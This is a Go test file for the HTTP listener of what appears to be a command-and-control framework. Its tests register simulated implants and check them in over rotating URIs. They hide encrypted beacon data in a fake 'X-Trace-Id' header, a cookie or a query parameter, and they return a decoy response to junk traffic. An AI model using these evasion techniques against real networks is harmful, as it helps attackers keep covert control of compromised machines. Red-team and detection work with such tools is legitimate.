package listener

import (
	"bytes"
	"crypto/rsa"
	"encoding/base64"
	"net/http"
	"net/http/httptest"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/phantom-c2/phantom/internal/agent"
	"github.com/phantom-c2/phantom/internal/crypto"
	"github.com/phantom-c2/phantom/internal/db"
	"github.com/phantom-c2/phantom/internal/protocol"
	"github.com/phantom-c2/phantom/internal/task"
)

func newTestListener(t *testing.T, profile *Profile) (*HTTPListener, *rsa.PrivateKey) {
	t.Helper()
	database, err := db.Open(filepath.Join(t.TempDir(), "test.db"))
	if err != nil {
		t.Fatalf("open db: %v", err)
	}
	priv, _, err := crypto.GenerateRSAKeyPair()
	if err != nil {
		t.Fatalf("generate rsa: %v", err)
	}
	l := NewHTTPListener(ListenerConfig{
		ID:       "test",
		Name:     "test",
		Type:     "http",
		BindAddr: "127.0.0.1:0",
		Profile:  profile,
		PrivKey:  priv,
		AgentMgr: agent.NewManager(database, 10, 20),
		TaskDisp: task.NewDispatcher(database),
		Database: database,
	})
	return l, priv
}

func beaconHandler(l *HTTPListener) http.Handler {
	mux := http.NewServeMux()
	for _, uri := range l.Profile.BeaconURIs() {
		mux.HandleFunc(uri, l.handleBeacon)
	}
	return mux
}

func makeRegisterEnv(t *testing.T, pub *rsa.PublicKey, implantID string) (*protocol.Envelope, []byte) {
	t.Helper()
	sessionKey, err := crypto.GenerateAESKey()
	if err != nil {
		t.Fatalf("aes key: %v", err)
	}
	payload, err := protocol.Marshal(protocol.RegisterRequest{
		Hostname: "testhost", Username: "tester", OS: "windows", Arch: "amd64",
		PID: 1234, ProcessName: "test.exe", InternalIP: "10.0.0.5", ImplantID: implantID,
	})
	if err != nil {
		t.Fatalf("marshal reg: %v", err)
	}
	enc, err := crypto.PackKeyExchange(pub, sessionKey, payload)
	if err != nil {
		t.Fatalf("pack key exchange: %v", err)
	}
	env := &protocol.Envelope{
		Version: protocol.ProtocolVersion,
		Type:    protocol.MsgRegisterRequest,
		Payload: enc,
	}
	return env, sessionKey
}

func postEnvelope(t *testing.T, h http.Handler, path string, env *protocol.Envelope, transform, param string) *httptest.ResponseRecorder {
	t.Helper()
	body, err := protocol.WrapForHTTP(env, time.Now().Unix())
	if err != nil {
		t.Fatalf("wrap: %v", err)
	}
	var req *http.Request
	switch transform {
	case "cookie":
		req = httptest.NewRequest("POST", "http://c2"+path, nil)
		req.AddCookie(&http.Cookie{Name: param, Value: base64.RawURLEncoding.EncodeToString(body)})
	case "header":
		req = httptest.NewRequest("POST", "http://c2"+path, nil)
		req.Header.Set(param, base64.RawURLEncoding.EncodeToString(body))
	case "uri":
		req = httptest.NewRequest("POST", "http://c2"+path+"?"+param+"="+base64.RawURLEncoding.EncodeToString(body), nil)
	default:
		req = httptest.NewRequest("POST", "http://c2"+path, bytes.NewReader(body))
		req.Header.Set("Content-Type", "application/json")
	}
	req.Header.Set("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) TestClient/1.0")
	rr := httptest.NewRecorder()
	h.ServeHTTP(rr, req)
	return rr
}

func TestBeaconTransformsAndRotation(t *testing.T) {
	p := &Profile{
		Name:          "test-malleable",
		RegisterURIs:  []string{"/a/reg1", "/a/reg2"},
		CheckInURIs:   []string{"/a/chk1", "/a/chk2"},
		UserAgent:     "Mozilla/5.0 TestClient/1.0",
		ContentType:   "application/json",
		DecoyResponse: `{"status":"ok"}`,
	}
	p.Normalize()
	p.Client.DataTransform = "header"
	p.Client.ParamName = "X-Trace-Id"
	p.Server.StatusCode = 201
	p.Server.Prepend = "pre:"
	p.Server.Append = ":post"

	l, priv := newTestListener(t, p)
	h := beaconHandler(l)

	// Register on one of the rotation URIs using the header transform
	env, sessionKey := makeRegisterEnv(t, &priv.PublicKey, "implant-abc")
	rr := postEnvelope(t, h, "/a/reg2", env, "header", "X-Trace-Id")
	if rr.Code != http.StatusCreated {
		t.Fatalf("register status = %d, want 201 (body %q)", rr.Code, rr.Body.String())
	}
	body := rr.Body.Bytes()
	if !strings.HasPrefix(string(body), "pre:") || !strings.HasSuffix(string(body), ":post") {
		t.Fatalf("response missing prepend/append transform: %q", string(body))
	}
	respEnv, err := protocol.UnwrapFromHTTP(body)
	if err != nil {
		t.Fatalf("unwrap transformed response: %v", err)
	}
	plain, err := protocol.OpenEnvelope(respEnv, sessionKey)
	if err != nil {
		t.Fatalf("open envelope: %v", err)
	}
	var regResp protocol.RegisterResponse
	if err := protocol.Unmarshal(plain, &regResp); err != nil {
		t.Fatalf("unmarshal register response: %v", err)
	}
	if regResp.AgentID == "" {
		t.Fatal("empty agent id in register response")
	}

	// Check in on a different rotation URI
	chkPayload, _ := protocol.Marshal(protocol.CheckInRequest{AgentID: regResp.AgentID})
	chkEnv, err := protocol.SealEnvelope(protocol.MsgCheckIn, sessionKey, chkPayload)
	if err != nil {
		t.Fatalf("seal checkin: %v", err)
	}
	rr2 := postEnvelope(t, h, "/a/chk1", chkEnv, "header", "X-Trace-Id")
	if rr2.Code != http.StatusCreated {
		t.Fatalf("checkin status = %d, want 201", rr2.Code)
	}
	if _, err := protocol.UnwrapFromHTTP(rr2.Body.Bytes()); err != nil {
		t.Fatalf("unwrap checkin response: %v", err)
	}

	// Cookie transform on a new registration
	p.Client.DataTransform = "cookie"
	p.Client.ParamName = "sess"
	env2, _ := makeRegisterEnv(t, &priv.PublicKey, "implant-cookie")
	rr3 := postEnvelope(t, h, "/a/reg1", env2, "cookie", "sess")
	if rr3.Code != http.StatusCreated {
		t.Fatalf("cookie-transform register status = %d, want 201", rr3.Code)
	}

	// URI/query transform
	p.Client.DataTransform = "uri"
	p.Client.ParamName = "q"
	env3, _ := makeRegisterEnv(t, &priv.PublicKey, "implant-uri")
	rr4 := postEnvelope(t, h, "/a/reg2", env3, "uri", "q")
	if rr4.Code != http.StatusCreated {
		t.Fatalf("uri-transform register status = %d, want 201", rr4.Code)
	}

	// Junk request still gets the decoy
	bad := httptest.NewRequest("POST", "http://c2/a/reg1", strings.NewReader("junk"))
	badRec := httptest.NewRecorder()
	h.ServeHTTP(badRec, bad)
	if badRec.Code != http.StatusOK || !strings.Contains(badRec.Body.String(), `"status":"ok"`) {
		t.Fatalf("expected decoy for junk request, got %d %q", badRec.Code, badRec.Body.String())
	}
}

func TestProfileNormalizeNestedYAML(t *testing.T) {
	p := &Profile{}
	p.Client.RegisterURIs = []string{"/x/1", "/x/2"}
	p.Client.CheckInURIs = []string{"/y/1"}
	p.Client.UserAgent = "UA"
	p.Client.Method = "post"
	p.Server.Headers = map[string]string{"Server": "nginx"}
	p.Client.DataTransform = "cookie"
	p.Client.ParamName = "sid"
	p.Normalize()
	p.Normalize()

	if p.RegisterURI != "/x/1" || p.CheckInURI != "/y/1" {
		t.Fatalf("primary URIs not normalized: %q %q", p.RegisterURI, p.CheckInURI)
	}
	got := p.BeaconURIs()
	if len(got) != 3 {
		t.Fatalf("BeaconURIs = %v, want 3 entries", got)
	}
	if p.UserAgent != "UA" || p.Headers["Server"] != "nginx" {
		t.Fatalf("nested client/server not merged: ua=%q headers=%v", p.UserAgent, p.Headers)
	}
	if p.Client.Method != "post" || p.Client.DataTransform != "cookie" || p.Client.ParamName != "sid" {
		t.Fatalf("client transform config lost: %+v", p.Client)
	}
	if !p.IsC2URI("/x/2") || !p.IsC2URI("/y/1") || p.IsC2URI("/z/1") {
		t.Fatalf("IsC2URI does not cover rotation list")
	}
}
